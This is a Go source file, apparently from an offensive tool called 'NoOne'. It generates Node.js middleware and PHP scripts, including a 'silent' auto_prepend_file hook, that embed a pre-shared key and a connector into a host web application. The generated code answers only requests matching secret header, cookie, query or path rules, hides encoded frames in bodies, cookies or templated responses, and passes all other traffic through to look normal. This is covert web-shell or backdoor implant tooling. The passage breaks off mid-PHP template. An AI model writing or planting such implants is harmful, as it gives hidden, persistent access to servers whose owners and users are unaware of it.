package scriptgen

import (
	"fmt"
	"sort"
	"strings"

	"noone/internal/javaclass"
	"noone/internal/nnep"
)

func isHookDeploymentProfile(runtime, profile string) bool {
	rt := strings.ToLower(strings.TrimSpace(runtime))
	prof := strings.ToLower(strings.TrimSpace(profile))
	switch rt {
	case "php":
		return prof == "prepend"
	case "dotnet":
		return prof == "" || prof == "aspnet-core"
	case "nodejs":
		return prof == "" || prof == "cjs" || prof == "esm"
	default:
		return false
	}
}

func isBodyRequestCarrier(carrierType string) bool {
	switch carrierType {
	case nnep.CarrierRawBody, nnep.CarrierTemplate, nnep.CarrierFormField, nnep.CarrierMultipartField:
		return true
	default:
		return false
	}
}

func hasNonBodyMatchRule(rules []nnep.MatchRule) bool {
	for _, r := range rules {
		switch strings.ToLower(strings.TrimSpace(r.Location)) {
		case "header", "query", "cookie", "path":
			return true
		}
	}
	return false
}

func validateProfileForDeployment(runtime, profile string, tp nnep.TrafficProfile) error {
	if !isHookDeploymentProfile(runtime, profile) {
		return nil
	}
	if !isBodyRequestCarrier(tp.Request.Carrier.Type) {
		return nil
	}
	if !hasNonBodyMatchRule(tp.Request.Match) {
		return fmt.Errorf("%w: hook profile %s/%s with body carrier %q requires at least one non-body match rule (header/query/cookie/path)",
			ErrInvalidInput, runtime, profile, tp.Request.Carrier.Type)
	}
	return nil
}

func splitResponseTemplate(spec nnep.ResponseSpec) (prefix, suffix string) {
	if spec.Carrier.Type != nnep.CarrierTemplate {
		return "", ""
	}
	idx := strings.Index(spec.Carrier.Template, "{{payload}}")
	if idx < 0 {
		return spec.Carrier.Template, ""
	}
	return spec.Carrier.Template[:idx], spec.Carrier.Template[idx+len("{{payload}}"):]
}

func canonicalMediaType(ct string) string {
	ct = strings.TrimSpace(ct)
	if idx := strings.IndexByte(ct, ';'); idx >= 0 {
		ct = ct[:idx]
	}
	return strings.ToLower(strings.TrimSpace(ct))
}

func sortedHeaderPairs(headers map[string]string) [][2]string {
	if len(headers) == 0 {
		return nil
	}
	keys := make([]string, 0, len(headers))
	for k := range headers {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	out := make([][2]string, 0, len(keys))
	for _, k := range keys {
		out = append(out, [2]string{k, headers[k]})
	}
	return out
}

func hasCacheControlHeader(headers map[string]string) bool {
	for k := range headers {
		if strings.EqualFold(strings.TrimSpace(k), "cache-control") {
			return true
		}
	}
	return false
}

func quoteJSString(s string) string {
	var b strings.Builder
	b.Grow(len(s) + 2)
	b.WriteByte('\'')
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\\':
			b.WriteString(`\\`)
		case '\'':
			b.WriteString(`\'`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			b.WriteByte(s[i])
		}
	}
	b.WriteByte('\'')
	return b.String()
}

func quoteDoubleString(s string) string {
	var b strings.Builder
	b.Grow(len(s) + 2)
	b.WriteByte('"')
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			b.WriteByte(s[i])
		}
	}
	b.WriteByte('"')
	return b.String()
}

func quoteScriptBlockDoubleString(s string) string {
	var b strings.Builder
	b.Grow(len(s) + 2)
	b.WriteByte('"')
	for i := 0; i < len(s); i++ {
		ch := s[i]
		if ch == '%' && i+1 < len(s) && s[i+1] == '>' {
			b.WriteString(`%" + ">`)
			i++
			continue
		}
		if ch == '<' && i+1 < len(s) && s[i+1] == '%' {
			b.WriteString(`<" + "%`)
			i++
			continue
		}
		switch ch {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			if ch < 0x20 {
				fmt.Fprintf(&b, `\u%04x`, ch)
			} else {
				b.WriteByte(ch)
			}
		}
	}
	b.WriteByte('"')
	return b.String()
}

func quotePHPString(s string) string {
	var b strings.Builder
	b.Grow(len(s) + 2)
	b.WriteByte('"')
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '$':
			b.WriteString(`\$`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			b.WriteByte(s[i])
		}
	}
	b.WriteByte('"')
	return b.String()
}

// ==================== Node.js (CJS / ESM) ====================

func generateNodeWithTrafficProfile(pskHex string, jsBytes []byte, esm bool, tp nnep.TrafficProfile) *GeneratedScript {
	connSrc := strings.TrimSpace(string(jsBytes))
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	maxReqBytes := tp.MaxEncodedRequestBytes()

	var rulesBuf strings.Builder
	rulesBuf.WriteByte('[')
	for i, r := range tp.Request.Match {
		if i > 0 {
			rulesBuf.WriteString(", ")
		}
		fmt.Fprintf(&rulesBuf, "{loc:%s, name:%s, op:%s, val:%s}",
			quoteJSString(strings.ToLower(strings.TrimSpace(r.Location))),
			quoteJSString(r.Name),
			quoteJSString(strings.ToLower(strings.TrimSpace(r.Op))),
			quoteJSString(r.Value),
		)
	}
	rulesBuf.WriteByte(']')

	var respHeadersBuf strings.Builder
	respHeadersBuf.WriteByte('[')
	for i, kv := range sortedHeaderPairs(tp.Response.Headers) {
		if i > 0 {
			respHeadersBuf.WriteString(", ")
		}
		fmt.Fprintf(&respHeadersBuf, "[%s, %s]", quoteJSString(kv[0]), quoteJSString(kv[1]))
	}
	respHeadersBuf.WriteByte(']')

	headerPreamble := "'use strict';\n// NoOne Management Script for Node.js 16 / 22+ (CommonJS) with compiled TrafficProfile.\n"
	connectorWrap := fmt.Sprintf(`const EmbeddedConnector = (() => {
  const mod = { exports: {} };
  (function (module, exports) {
%s
  })(mod, mod.exports);
  return mod.exports;
})();`, connSrc)
	exportFn := "async function nooneMiddleware(req, res, next) {"
	footer := "nooneMiddleware.handle = nooneMiddleware;\nmodule.exports = nooneMiddleware;\n"
	profileID := "cjs"
	filename := "noone-middleware.js"
	if esm {
		headerPreamble = "// NoOne Management Script for Node.js 16 / 22+ (ES Module) with compiled TrafficProfile.\nimport { createRequire } from 'node:module';\nconst require = createRequire(import.meta.url);\n"
		connectorWrap = fmt.Sprintf(`const EmbeddedConnector = (() => {
  const mod = { exports: {} };
  (function (module, exports, require) {
%s
  })(mod, mod.exports, require);
  return mod.exports;
})();`, connSrc)
		exportFn = "export async function nooneMiddleware(req, res, next) {"
		footer = "nooneMiddleware.handle = nooneMiddleware;\nexport default nooneMiddleware;\n"
		profileID = "esm"
		filename = "noone-middleware.mjs"
	}

	content := fmt.Sprintf(`%s
const NOONE_PSK_HEX = %s;
const NN_MIN_FRAME_SIZE = 31;
const NN_MAX_WIRE_FRAME = %d;
const NN_MAX_NON_BODY = %d;
const NN_CFG = {
  reqMethod: %s,
  reqContentType: %s,
  reqMatch: %s,
  reqCarrier: %s,
  reqField: %s,
  reqLeft: %s,
  reqRight: %s,
  reqEncoding: %s,
  maxReqBytes: %d,
  respStatus: %d,
  respContentType: %s,
  respHeaders: %s,
  respHasCacheControl: %t,
  respCarrier: %s,
  respField: %s,
  respPrefix: %s,
  respSuffix: %s,
  respEncoding: %s,
  fbStatus: %d,
  fbContentType: %s,
  fbBody: %s,
};

%s

const connector = new EmbeddedConnector.NoOneConnector(Buffer.from(NOONE_PSK_HEX, 'hex'));

function nnGetHeaderValues(req, name) {
  const target = name.toLowerCase();
  const out = [];
  if (Array.isArray(req.rawHeaders)) {
    for (let i = 0; i + 1 < req.rawHeaders.length; i += 2) {
      if (String(req.rawHeaders[i]).toLowerCase() === target) {
        out.push(String(req.rawHeaders[i + 1]));
      }
    }
    if (out.length > 0) return out;
  }
  const v = req.headers && req.headers[target];
  if (Array.isArray(v)) return v.map(String);
  if (typeof v === 'string') return [v];
  return out;
}

function nnParseCookies(headerVal) {
  const map = Object.create(null);
  if (!headerVal) return map;
  const parts = String(headerVal).split(';');
  for (let i = 0; i < parts.length; i++) {
    const part = parts[i].trim();
    const eq = part.indexOf('=');
    if (eq > 0) {
      const k = part.slice(0, eq).trim();
      const v = part.slice(eq + 1).trim();
      if (k) {
        if (!map[k]) map[k] = [];
        map[k].push(v);
      }
    }
  }
  return map;
}

function nnMatchVal(actual, op, expected) {
  if (op === 'exists') return actual !== undefined && actual !== null && actual !== '';
  if (actual === undefined || actual === null) return false;
  if (op === 'exact') return actual === expected;
  if (op === 'prefix') return actual.startsWith(expected);
  if (op === 'contains') return actual.includes(expected);
  return false;
}

function nnCheckGate(req, urlObj, cookies) {
  if (String(req.method || '').toUpperCase() !== NN_CFG.reqMethod) return false;
  const rawCT = String((req.headers && req.headers['content-type']) || '');
  if (NN_CFG.reqContentType) {
    const media = rawCT.split(';')[0].trim().toLowerCase();
    if (media !== NN_CFG.reqContentType) return false;
  }
  for (let i = 0; i < NN_CFG.reqMatch.length; i++) {
    const r = NN_CFG.reqMatch[i];
    let ok = false;
    if (r.loc === 'header') {
      const vals = nnGetHeaderValues(req, r.name);
      for (let j = 0; j < vals.length; j++) {
        if (nnMatchVal(vals[j], r.op, r.val)) { ok = true; break; }
      }
    } else if (r.loc === 'query') {
      const vals = urlObj.searchParams.getAll(r.name);
      for (let j = 0; j < vals.length; j++) {
        if (nnMatchVal(vals[j], r.op, r.val)) { ok = true; break; }
      }
    } else if (r.loc === 'cookie') {
      const vals = cookies[r.name] || [];
      for (let j = 0; j < vals.length; j++) {
        if (nnMatchVal(vals[j], r.op, r.val)) { ok = true; break; }
      }
    } else if (r.loc === 'content_type') {
      ok = nnMatchVal(rawCT, r.op, r.val);
    } else if (r.loc === 'path') {
      ok = nnMatchVal(urlObj.pathname, r.op, r.val);
    }
    if (!ok) return false;
  }
  return true;
}

function nnReadBodyCapped(req, maxBytes) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let total = 0;
    let settled = false;
    const cleanup = () => {
      req.removeListener('data', onData);
      req.removeListener('end', onEnd);
      req.removeListener('aborted', onAborted);
      req.removeListener('error', onError);
    };
    const done = (err, val) => {
      if (settled) return;
      settled = true;
      cleanup();
      if (err) reject(err);
      else resolve(val);
    };
    const onData = (c) => {
      const buf = Buffer.isBuffer(c) ? c : Buffer.from(c);
      chunks.push(buf);
      total += buf.length;
      if (total > maxBytes) {
        req.pause();
        done(null, { buffer: null, prefix: Buffer.concat(chunks), total, overflow: true });
      }
    };
    const onEnd = () => done(null, { buffer: Buffer.concat(chunks), prefix: null, total, overflow: false });
    const onAborted = () => done(new Error('request aborted'));
    const onError = (err) => done(err);
    req.on('data', onData);
    req.on('end', onEnd);
    req.on('aborted', onAborted);
    req.on('error', onError);
  });
}

function nnBindReadableProxy(req, src) {
  req.on = src.on.bind(src);
  req.once = src.once.bind(src);
  req.addListener = src.addListener.bind(src);
  req.removeListener = src.removeListener.bind(src);
  req.off = src.off.bind(src);
  req.read = src.read.bind(src);
  req.pipe = src.pipe.bind(src);
  req.resume = src.resume.bind(src);
  req.pause = src.pause.bind(src);
  req.setEncoding = src.setEncoding.bind(src);
  req[Symbol.asyncIterator] = src[Symbol.asyncIterator].bind(src);
  Object.defineProperty(req, 'readableEnded', { get: () => src.readableEnded, configurable: true });
  Object.defineProperty(req, 'readable', { get: () => src.readable, configurable: true });
}

function nnReplayEndedBody(req, buf) {
  req.rawBody = buf;
  const { Readable } = require('node:stream');
  nnBindReadableProxy(req, Readable.from(buf.length > 0 ? [buf] : []));
}

function nnReplayOverflowBody(req, prefix) {
  const { PassThrough } = require('node:stream');
  const merged = new PassThrough();
  if (prefix && prefix.length > 0) merged.write(prefix);
  if (req.readableEnded) {
    merged.end();
  } else {
    req.on('data', (chunk) => merged.write(chunk));
    req.once('end', () => merged.end());
    req.once('error', (err) => merged.destroy(err));
    req.resume();
  }
  req.on = merged.on.bind(merged);
  req.once = merged.once.bind(merged);
  req.addListener = merged.addListener.bind(merged);
  req.removeListener = merged.removeListener.bind(merged);
  req.off = merged.off.bind(merged);
  req.pipe = merged.pipe.bind(merged);
  req.setEncoding = merged.setEncoding.bind(merged);
  req[Symbol.asyncIterator] = merged[Symbol.asyncIterator].bind(merged);
}

function nnExtractAnchored(buf, leftStr, rightStr) {
  if (!leftStr && !rightStr) return buf;
  let start = 0;
  if (leftStr) {
    const lb = Buffer.from(leftStr, 'utf8');
    const idx = buf.indexOf(lb);
    if (idx < 0) return null;
    start = idx + lb.length;
  }
  if (!rightStr) return buf.subarray(start);
  const rb = Buffer.from(rightStr, 'utf8');
  const end = buf.indexOf(rb, start);
  if (end < 0) return null;
  return buf.subarray(start, end);
}

function nnExtractMultipart(buf, rawCT, fieldName) {
  const m = /boundary=(?:"([^"]+)"|([^;\s]+))/i.exec(rawCT || '');
  if (!m) return null;
  const boundary = m[1] || m[2];
  const delim = Buffer.from('--' + boundary, 'utf8');
  const sep = Buffer.from('\r\n\r\n', 'utf8');
  let pos = buf.indexOf(delim);
  while (pos >= 0) {
    let partStart = pos + delim.length;
    if (partStart + 1 < buf.length && buf[partStart] === 0x2d && buf[partStart + 1] === 0x2d) break;
    if (partStart + 1 < buf.length && buf[partStart] === 0x0d && buf[partStart + 1] === 0x0a) partStart += 2;
    const nextPos = buf.indexOf(delim, partStart);
    if (nextPos < 0) break;
    let partEnd = nextPos;
    if (partEnd >= 2 && buf[partEnd - 2] === 0x0d && buf[partEnd - 1] === 0x0a) partEnd -= 2;
    const hdrEnd = buf.indexOf(sep, partStart);
    if (hdrEnd >= 0 && hdrEnd < partEnd) {
      const hdrText = buf.subarray(partStart, hdrEnd).toString('utf8');
      const nameMatch = /content-disposition:[^\r\n]*\bname="([^"]*)"/i.exec(hdrText);
      if (nameMatch && nameMatch[1] === fieldName) {
        return buf.subarray(hdrEnd + 4, partEnd);
      }
    }
    pos = nextPos;
  }
  return null;
}

function nnDecodeBytes(buf, encoding) {
  if (!buf) return null;
  if (encoding === 'raw') return buf;
  const s = buf.toString('utf8').trim();
  if (!s) return null;
  if (encoding === 'hex') {
    if (s.length %% 2 !== 0 || !/^[0-9a-fA-F]+$/.test(s)) return null;
    return Buffer.from(s, 'hex');
  }
  if (encoding === 'base64url') {
    if (s.includes('+') || s.includes('/')) return null;
    let std = s.replace(/-/g, '+').replace(/_/g, '/').replace(/=+$/, '');
    if (!/^[A-Za-z0-9+/]+$/.test(std)) return null;
    const pad = (4 - (std.length %% 4)) %% 4;
    if (pad > 0) std += '='.repeat(pad);
    return Buffer.from(std, 'base64');
  }
  if (encoding === 'base64') {
    if (!/^[A-Za-z0-9+/=]+$/.test(s)) return null;
    return Buffer.from(s, 'base64');
  }
  return null;
}

function nnEncodeBytes(buf, encoding) {
  if (encoding === 'raw') return buf;
  if (encoding === 'hex') return Buffer.from(buf.toString('hex'), 'utf8');
  if (encoding === 'base64') return Buffer.from(buf.toString('base64'), 'utf8');
  if (encoding === 'base64url') {
    return Buffer.from(buf.toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''), 'utf8');
  }
  return null;
}

function nnWriteResponse(res, outWire) {
  const encoded = nnEncodeBytes(outWire, NN_CFG.respEncoding);
  if (!encoded) {
    res.writeHead(500);
    res.end();
    return;
  }
  const headers = {};
  if (!NN_CFG.respHasCacheControl) headers['Cache-Control'] = 'no-store';
  for (let i = 0; i < NN_CFG.respHeaders.length; i++) {
    headers[NN_CFG.respHeaders[i][0]] = NN_CFG.respHeaders[i][1];
  }
  if (NN_CFG.respContentType) headers['Content-Type'] = NN_CFG.respContentType;
  let body = Buffer.alloc(0);
  if (NN_CFG.respCarrier === 'raw_body') {
    body = encoded;
  } else if (NN_CFG.respCarrier === 'template') {
    body = Buffer.concat([Buffer.from(NN_CFG.respPrefix, 'utf8'), encoded, Buffer.from(NN_CFG.respSuffix, 'utf8')]);
  } else if (NN_CFG.respCarrier === 'header') {
    if (encoded.length > NN_MAX_NON_BODY) { res.writeHead(500); res.end(); return; }
    headers[NN_CFG.respField] = encoded.toString('utf8');
  } else if (NN_CFG.respCarrier === 'cookie') {
    if (encoded.length > NN_MAX_NON_BODY) { res.writeHead(500); res.end(); return; }
    headers['Set-Cookie'] = NN_CFG.respField + '=' + encoded.toString('utf8') + '; Path=/; HttpOnly';
  }
  headers['Content-Length'] = body.length;
  res.writeHead(NN_CFG.respStatus, headers);
  res.end(body);
}

%s
  const passThrough = () => {
    if (typeof next === 'function') {
      next();
      return;
    }
    const fb = Buffer.from(NN_CFG.fbBody, 'utf8');
    res.writeHead(NN_CFG.fbStatus, {
      'Content-Type': NN_CFG.fbContentType,
      'Content-Length': fb.length,
    });
    res.end(fb);
  };

  let urlObj;
  try {
    urlObj = new URL(req.url || '/', 'http://localhost');
  } catch (_) {
    passThrough();
    return;
  }
  const cookies = nnParseCookies(req.headers && req.headers.cookie);
  if (!nnCheckGate(req, urlObj, cookies)) {
    passThrough();
    return;
  }

  let carrierBuf = null;
  let rawBodyBuf = null;
  const isBody = NN_CFG.reqCarrier === 'raw_body' || NN_CFG.reqCarrier === 'template' || NN_CFG.reqCarrier === 'form_field' || NN_CFG.reqCarrier === 'multipart_field';
  if (isBody) {
    const cl = req.headers && req.headers['content-length'] ? parseInt(req.headers['content-length'], 10) : -1;
    if (Number.isFinite(cl) && cl >= 0 && cl > NN_CFG.maxReqBytes) {
      passThrough();
      return;
    }
    let bodyInfo;
    try {
      bodyInfo = await nnReadBodyCapped(req, NN_CFG.maxReqBytes);
    } catch (_) {
      passThrough();
      return;
    }
    if (!bodyInfo.buffer) {
      if (bodyInfo.overflow && bodyInfo.prefix) nnReplayOverflowBody(req, bodyInfo.prefix);
      passThrough();
      return;
    }
    rawBodyBuf = bodyInfo.buffer;
    if (NN_CFG.reqCarrier === 'raw_body') {
      carrierBuf = rawBodyBuf;
    } else if (NN_CFG.reqCarrier === 'template') {
      carrierBuf = nnExtractAnchored(rawBodyBuf, NN_CFG.reqLeft, NN_CFG.reqRight);
    } else if (NN_CFG.reqCarrier === 'form_field') {
      const val = new URLSearchParams(rawBodyBuf.toString('utf8')).get(NN_CFG.reqField);
      carrierBuf = val !== null ? Buffer.from(val, 'utf8') : null;
    } else if (NN_CFG.reqCarrier === 'multipart_field') {
      carrierBuf = nnExtractMultipart(rawBodyBuf, String((req.headers && req.headers['content-type']) || ''), NN_CFG.reqField);
    }
  } else if (NN_CFG.reqCarrier === 'header') {
    const vals = nnGetHeaderValues(req, NN_CFG.reqField);
    if (vals.length > 0 && vals[0].length <= NN_MAX_NON_BODY) carrierBuf = Buffer.from(vals[0], 'utf8');
  } else if (NN_CFG.reqCarrier === 'cookie') {
    const vals = cookies[NN_CFG.reqField];
    if (Array.isArray(vals) && vals.length > 0 && vals[0].length <= NN_MAX_NON_BODY) carrierBuf = Buffer.from(vals[0], 'utf8');
  } else if (NN_CFG.reqCarrier === 'query') {
    const val = urlObj.searchParams.get(NN_CFG.reqField);
    if (typeof val === 'string' && val.length <= NN_MAX_NON_BODY) carrierBuf = Buffer.from(val, 'utf8');
  }

  const wire = nnDecodeBytes(carrierBuf, NN_CFG.reqEncoding);
  if (wire && wire.length >= NN_MIN_FRAME_SIZE && wire.length <= NN_MAX_WIRE_FRAME) {
    let out = null;
    try {
      out = await connector.handleInboundFrameAsync(wire, Math.floor(Date.now() / 1000));
    } catch (_) {
      out = null;
    }
    if (out !== null) {
      nnWriteResponse(res, out);
      return;
    }
  }

  if (rawBodyBuf !== null) nnReplayEndedBody(req, rawBodyBuf);
  passThrough();
}

%s`,
		headerPreamble,
		quoteJSString(pskHex),
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		quoteJSString(tp.Request.Method),
		quoteJSString(reqCT),
		rulesBuf.String(),
		quoteJSString(tp.Request.Carrier.Type),
		quoteJSString(tp.Request.Carrier.FieldName),
		quoteJSString(tp.Request.Carrier.LeftAnchor),
		quoteJSString(tp.Request.Carrier.RightAnchor),
		quoteJSString(tp.Request.Encoding),
		maxReqBytes,
		tp.Response.StatusCode,
		quoteJSString(tp.Response.ContentType),
		respHeadersBuf.String(),
		hasCacheControlHeader(tp.Response.Headers),
		quoteJSString(tp.Response.Carrier.Type),
		quoteJSString(tp.Response.Carrier.FieldName),
		quoteJSString(respPrefix),
		quoteJSString(respSuffix),
		quoteJSString(tp.Response.Encoding),
		tp.Response.FallbackStatus,
		quoteJSString(tp.Response.FallbackContentType),
		quoteJSString(tp.Response.FallbackBody),
		connectorWrap,
		exportFn,
		footer,
	)

	base := generateNode(pskHex, jsBytes)
	if esm {
		base = generateNodeESM(pskHex, jsBytes)
	}
	return &GeneratedScript{
		Runtime:       "nodejs",
		Profile:       profileID,
		Filename:      filename,
		ContentType:   "text/javascript; charset=utf-8",
		Content:       content,
		DeployGuide:   base.DeployGuide,
		RollbackGuide: base.RollbackGuide,
		SHA256:        sha256HexString(content),
	}
}

// ==================== PHP (standalone / prepend) ====================

func generatePHPWithTrafficProfile(pskHex string, phpBytes []byte, prependMode bool, tp nnep.TrafficProfile) *GeneratedScript {
	connSrc := strings.TrimSpace(string(phpBytes))
	connSrc = strings.TrimPrefix(connSrc, "<?php")
	connSrc = strings.TrimSpace(connSrc)

	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	maxReqBytes := tp.MaxEncodedRequestBytes()

	var rulesBuf strings.Builder
	rulesBuf.WriteString("array(")
	for i, r := range tp.Request.Match {
		if i > 0 {
			rulesBuf.WriteString(", ")
		}
		fmt.Fprintf(&rulesBuf, "array(%s, %s, %s, %s)",
			quotePHPString(strings.ToLower(strings.TrimSpace(r.Location))),
			quotePHPString(r.Name),
			quotePHPString(strings.ToLower(strings.TrimSpace(r.Op))),
			quotePHPString(r.Value),
		)
	}
	rulesBuf.WriteByte(')')

	var respHeadersBuf strings.Builder
	respHeadersBuf.WriteString("array(")
	for i, kv := range sortedHeaderPairs(tp.Response.Headers) {
		if i > 0 {
			respHeadersBuf.WriteString(", ")
		}
		fmt.Fprintf(&respHeadersBuf, "array(%s, %s)", quotePHPString(kv[0]), quotePHPString(kv[1]))
	}
	respHeadersBuf.WriteByte(')')

	preferFile := "false"
	if tp.Request.Carrier.Type == nnep.CarrierMultipartField && tp.Request.Carrier.FileName != "" {
		preferFile = "true"
	}

	tailSnippet := fmt.Sprintf(`    if (basename(__FILE__) === basename(isset($_SERVER['SCRIPT_FILENAME']) ? $_SERVER['SCRIPT_FILENAME'] : '')) {
        if (function_exists('http_response_code')) {
            http_response_code(%d);
        } else {
            header('HTTP/1.1 %d', true, %d);
        }
        if (%s !== '') header('Content-Type: ' . %s);
        echo %s;
    }`, tp.Response.FallbackStatus, tp.Response.FallbackStatus, tp.Response.FallbackStatus, quotePHPString(tp.Response.FallbackContentType), quotePHPString(tp.Response.FallbackContentType), quotePHPString(tp.Response.FallbackBody))
	headerComment := "// NoOne Official Management Script for PHP 5.3 - 8.x with compiled TrafficProfile."
	filename := "noone.php"
	profileID := "standalone"
	if prependMode {
		tailSnippet = "    // Silent prepend mode: pass through untouched to the target PHP application."
		headerComment = "// NoOne Silent auto_prepend_file / Framework Hook for PHP 5.3 - 8.x with compiled TrafficProfile."
		filename = "noone-prepend.php"
		profileID = "prepend"
	}

	content := fmt.Sprintf(`<?php
%s
// Inline PSK mode: zero host environment variables required; only core hash extension needed.

if (!defined('NN_MIN_FRAME_SIZE')) define('NN_MIN_FRAME_SIZE', 31);
if (!defined('NN_MAX_WIRE_FRAME')) define('NN_MAX_WIRE_FRAME', %d);
if (!defined('NN_MAX_NON_BODY')) define('NN_MAX_NON_BODY', %d);

if (!class_exists('NoOneConnector', false)) {
%s
}

call_user_func(function () {
    $pskHex = %s;
    $cfg = array(
        'req_method' => %s,
        'req_ct' => %s,
        'req_match' => %s,
        'req_carrier' => %s,
        'req_field' => %s,
        'req_prefer_file' => %s,
        'req_left' => %s,
        'req_right' => %s,
        'req_encoding' => %s,
        'max_req_bytes' => %d,
        'resp_status' => %d,
        'resp_ct' => %s,
        'resp_headers' => %s,
        'resp_has_cc' => %s,
        'resp_carrier' => %s,
        'resp_field' => %s,
        'resp_prefix' => %s,
        'resp_suffix' => %s,
        'resp_encoding' => %s
    );

    $getHeaderVals = function ($name) {
        $target = strtolower($name);
        $vals = array();
        if (function_exists('getallheaders')) {
            $all = @getallheaders();
            if (is_array($all)) {
                foreach ($all as $k => $v) {
                    if (strtolower((string) $k) === $target) {
                        if (is_array($v)) {
                            foreach ($v as $item) $vals[] = (string) $item;
                        } else {
                            $vals[] = (string) $v;
                        }
                    }
                }
            }
        }
        if (count($vals) > 0) return $vals;
        $key = 'HTTP_' . strtoupper(str_replace('-', '_', $name));
        if (isset($_SERVER[$key])) return array((string) $_SERVER[$key]);
        if ($target === 'content-type' && isset($_SERVER['CONTENT_TYPE'])) return array((string) $_SERVER['CONTENT_TYPE']);
        if ($target === 'content-length' && isset($_SERVER['CONTENT_LENGTH'])) return array((string) $_SERVER['CONTENT_LENGTH']);
        return $vals;
    };

    $parsePairs = function ($raw, $sep, $urlDecode) {
        $out = array();
        if (!is_string($raw) || $raw === '') return $out;
        $parts = explode($sep, $raw);
        foreach ($parts as $part) {
            $part = $urlDecode ? $part : trim($part);
            if ($part === '') continue;
            $eq = strpos($part, '=');
            if ($eq === false) {
                $k = $urlDecode ? urldecode($part) : trim($part);
                $v = '';
            } else {
                $k = substr($part, 0, $eq);
                $v = substr($part, $eq + 1);
                if ($urlDecode) {
                    $k = urldecode($k);
                    $v = urldecode($v);
                } else {
                    $k = trim($k);
                    $v = trim($v);
                }
            }
            if ($k !== '') {
                if (!isset($out[$k])) $out[$k] = array();
                $out[$k][] = $v;
            }
        }
        return $out;
    };

    $matchVal = function ($actual, $op, $expected) {
        if ($op === 'exists') return is_string($actual) && $actual !== '';
        if (!is_string($actual)) return false;
        if ($op === 'exact') return $actual === $expected;
        if ($op === 'prefix') return $expected === '' || strpos($actual, $expected) === 0;
        if ($op === 'contains') return $expected === '' || strpos($actual, $expected) !== false;
        return false;
    };

    $readRawInput = function ($maxBytes) {
        $declared = isset($_SERVER['CONTENT_LENGTH']) && is_numeric($_SERVER['CONTENT_LENGTH']) ? (int) $_SERVER['CONTENT_LENGTH'] : -1;
        if ($declared >= 0 && $declared > $maxBytes) return null;
        $fp = @fopen('php://input', 'rb');
        if ($fp === false) return null;
        $raw = '';
        $len = 0;
        while (!feof($fp)) {
            $chunk = fread($fp, 8192);
            if ($chunk === false || $chunk === '') break;
            $len += strlen($chunk);
            if ($len > $maxBytes) {
                fclose($fp);
                return null;
            }
            $raw .= $chunk;
        }
        fclose($fp);
        return $raw;
    };

    $extractMultipart = function ($raw, $rawCT, $fieldName) {
        if (!is_string($raw) || $raw === '') return null;
        if (!preg_match('/boundary=(?:"([^"]+)"|([^;\s]+))/i', (string) $rawCT, $m)) return null;
        $boundary = isset($m[1]) && $m[1] !== '' ? $m[1] : $m[2];
        $delim = '--' . $boundary;
        $delimLen = strlen($delim);
        $pos = strpos($raw, $delim);
        while ($pos !== false) {
            $partStart = $pos + $delimLen;
            if (substr($raw, $partStart, 2) === '--') break;
            if (substr($raw, $partStart, 2) === "\r\n") $partStart += 2;
            $nextPos = strpos($raw, $delim, $partStart);
            if ($nextPos === false) break;
            $partEnd = $nextPos;
            if ($partEnd >= 2 && substr($raw, $partEnd - 2, 2) === "\r\n") $partEnd -= 2;
            $hdrEnd = strpos($raw, "\r\n\r\n", $partStart);
            if ($hdrEnd !== false && $hdrEnd < $partEnd) {
                $hdr = substr($raw, $partStart, $hdrEnd - $partStart);
                if (preg_match('/content-disposition:[^\r\n]*\bname="([^"]*)"/i', $hdr, $nm) && $nm[1] === $fieldName) {
                    return substr($raw, $hdrEnd + 4, $partEnd - ($hdrEnd + 4));
                }
            }
            $pos = $nextPos;
        }
        return null;
    };

    $decodePayload = function ($raw, $encoding) {
        if (!is_string($raw)) return null;
        if ($encoding === 'raw') return $raw;
        $s = trim($raw);
        if ($s === '') return null;
        if ($encoding === 'hex') {
            if ((strlen($s) %% 2) !== 0 || !preg_match('/^[0-9a-fA-F]+$/', $s)) return null;
            $out = @pack('H*', $s);
            return is_string($out) ? $out : null;
        }
        if ($encoding === 'base64url') {
            if (strpos($s, '+') !== false || strpos($s, '/') !== false) return null;
            $std = rtrim(strtr($s, '-_', '+/'), '=');
            if (!preg_match('/^[A-Za-z0-9+\/]+$/', $std)) return null;
            $pad = (4 - (strlen($std) %% 4)) %% 4;
            if ($pad > 0) $std .= str_repeat('=', $pad);
            $out = base64_decode($std, true);
            return $out === false ? null : $out;
        }
        if ($encoding === 'base64') {
            $out = base64_decode($s, true);
            return $out === false ? null : $out;
        }
        return null;
    };

    $encodePayload = function ($raw, $encoding) {
        if ($encoding === 'raw') return $raw;
        if ($encoding === 'hex') return bin2hex($raw);
        if ($encoding === 'base64') return base64_encode($raw);
        if ($encoding === 'base64url') return rtrim(strtr(base64_encode($raw), '+/', '-_'), '=');
        return null;
    };

    $method = isset($_SERVER['REQUEST_METHOD']) ? (string) $_SERVER['REQUEST_METHOD'] : 'GET';
    $rawCT = isset($_SERVER['CONTENT_TYPE']) ? (string) $_SERVER['CONTENT_TYPE'] : (isset($_SERVER['HTTP_CONTENT_TYPE']) ? (string) $_SERVER['HTTP_CONTENT_TYPE'] : '');
    $queryPairs = $parsePairs(isset($_SERVER['QUERY_STRING']) ? (string) $_SERVER['QUERY_STRING'] : '', '&', true);
